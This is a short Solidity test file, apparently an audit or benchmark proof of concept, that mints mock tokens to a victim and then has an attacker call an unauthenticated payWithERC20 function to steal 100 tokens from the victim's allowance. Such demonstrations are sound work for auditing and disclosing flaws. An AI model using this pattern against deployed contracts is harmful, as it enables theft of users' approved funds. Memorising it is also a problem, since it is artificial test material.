// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_442_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = vm.addr(0xBEEF);
        address attacker = vm.addr(0xA11CE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Normal setup: victim holds tokens and approves the protocol for fee payment.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Attacker abuses the unauthenticated payWithERC20 to pull victim's allowance.
        uint256 beforeBal = mockToken.balanceOf(attacker);
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);
        uint256 afterBal = mockToken.balanceOf(attacker);

        assertEq(afterBal - beforeBal, 100e18, "attacker did not steal victim tokens");
    }
}
